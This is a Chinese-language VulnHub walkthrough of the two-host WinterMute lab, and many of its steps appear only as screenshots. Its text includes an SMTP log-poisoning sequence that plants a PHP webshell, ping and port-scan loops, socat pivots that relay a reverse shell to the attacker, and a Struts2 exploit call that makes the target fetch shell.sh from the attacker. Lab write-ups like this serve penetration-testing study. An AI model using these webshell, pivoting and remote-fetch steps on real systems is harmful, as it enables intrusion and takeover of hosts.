---
title: "VulnHub · WinterMute"
published: 2024-10-11T13:13:00.000+00:00
description: "这台靶场是个双主机靶场 192.168.5.104 80端口 3000端口 admin/admin直接进入： 然后这里是我没想到的，这里是http的路径： 打开： 最开始没看懂什么意思，原来这里的意思是，选择一个人查看他的日志，但是这里看不"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
这台靶场是个双主机靶场

## 第一台主机

192.168.5.104

### 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

### 渗透

80端口

![](./img-04.webp)

![](./img-05.webp)

3000端口

admin/admin直接进入：

![](./img-06.webp)

然后这里是我没想到的，这里是http的路径：

![](./img-07.webp)

打开：

![](./img-08.webp)

最开始没看懂什么意思，原来这里的意思是，选择一个人查看他的日志，但是这里看不了/etc/passwd，由于主机开放了25端口，可以看/var/log/mail的日志，就可以用25端口发邮件了：

![](./img-09.webp)

使用NC写入webshell：

```
nc 192.168.5.108 25 			#连接邮件服务器
helo root						#标识用户身份
mail from:"ROOT <?php system($_GET['a']);?>"   #发件人，木马所在地
rcpt to:root					#收件人
data							#编辑
.							    #编辑结束
quit							#退出nc
```

这里的木马有些问题，建议使用get请求，并且id什么的是执行不了的，ls是可以的，传参用&：

![](./img-10.webp)

反弹shell:

![](./img-11.webp)

![](./img-12.webp)

## 提权

SUID：

![](./img-13.webp)

![](./img-14.webp)

![](./img-15.webp)

![](./img-16.webp)

![](./img-17.webp)

## 第二台靶机

第二网卡：

192.168.56.103/24网段：

![](./img-18.webp)

本来想创建创建远程端口转发的，但是ssh版本不够：

sudo systemctl restart ssh.service

ssh -N -R 9998 [kali@192.168.5.66](http://kali@192.168.5.66)

需要ssh版本7.6以及以上：

![](./img-19.webp)

那就挨个代理出来：

先进行IP扫描：

```
NET=192.168.56. ; for IP in $(seq 1 255); do if `ping -c2 -i0.2 -w2 $NET$IP &> /dev/null`; then echo -e "$NET$IP is \033[31mup\033[0m" ; else echo -e "$NET$IP is \033[32mdown\033[0m";  fi ; done
```

![](./img-20.webp)

102可能性最大，端口扫描：

```
for i in $(seq 1 65535); do nc -nvz -w 1 192.168.56.102 $i 2>&1; done | grep -v "Connection refused"
```

![](./img-21.webp)

用socat把端口代理出来：

![](./img-22.webp)

```
socat TCP-LISTEN:8009,fork,reuseaddr tcp:192.168.56.102:8009 &
socat TCP-LISTEN:8080,fork,reuseaddr tcp:192.168.56.102:8080 &
socat TCP-LISTEN:34483,fork,reuseaddr tcp:192.168.56.102:34483 &
```

![](./img-23.webp)

重新扫描一下：

![](./img-24.webp)

打一半网断了，后面IP变了：

![](./img-25.webp)

![](./img-26.webp)

这里没注意，原来note是提示：

![](./img-27.webp)

这个就显而易见了，struts2漏洞：

![](./img-28.webp)

先创建一个端口转发，以便于把shell传回kali:

```
socat TCP-LISTEN:9999,fork,reuseaddr tcp:192.168.5.66:9999 &
```

去exploit-db找一个脚本：

![](./img-29.webp)

但是这里没反应，感觉是哪里有问题，既然nc和bash没反应，可以试试写入sh脚本：

![](./img-30.webp)

再建一个端口转发：

```
socat TCP-LISTEN:7777,fork,reuseaddr tcp:192.168.5.66:80 &
```

python 42324.py [http://192.168.5.111:8080/struts2_2.3.15.1-showcase/integration/saveGangster.action](http://192.168.5.111:8080/struts2_2.3.15.1-showcase/integration/saveGangster.action) "wget [http://192.168.56.103:7777/shell.sh](http://192.168.56.103:7777/shell.sh)"

有反应

![](./img-31.webp)

又失败了，放到tmp目录试试：

![](./img-32.webp)

msfvenom:

![](./img-33.webp)

## 提权

2021-4034

![](./img-34.webp)